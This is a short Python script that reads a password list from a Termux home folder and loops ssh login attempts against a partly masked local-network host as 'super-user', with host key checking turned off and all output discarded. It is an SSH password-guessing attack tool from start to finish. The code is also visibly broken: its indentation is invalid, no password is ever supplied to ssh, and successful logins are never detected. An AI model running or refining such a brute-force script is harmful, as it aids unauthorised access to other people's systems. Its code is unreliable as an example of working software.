import subprocess
import time

with open("/data/data/com.termux/files/home/test_pass.txt") as f:
passwords = [line.strip() for line in f if line.strip()]

for pwd in passwords:
try:
    subprocess.run(
        [
            "timeout", "2",
            "ssh",
            "-o", "PreferredAuthentications=password",
            "-o", "PubkeyAuthentication=no",
            "-o", "StrictHostKeyChecking=no",
            "-o", "NumberOfPasswordPrompts=1",
            "-o", "ConnectTimeout=2",
            "-p", "22",
            "super-user@192.168.*.***",
            "exit",
        ],
        stdin=subprocess.DEVNULL,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        check=False,
    )
except Exception:
    pass
time.sleep(0.2)

print("Done")
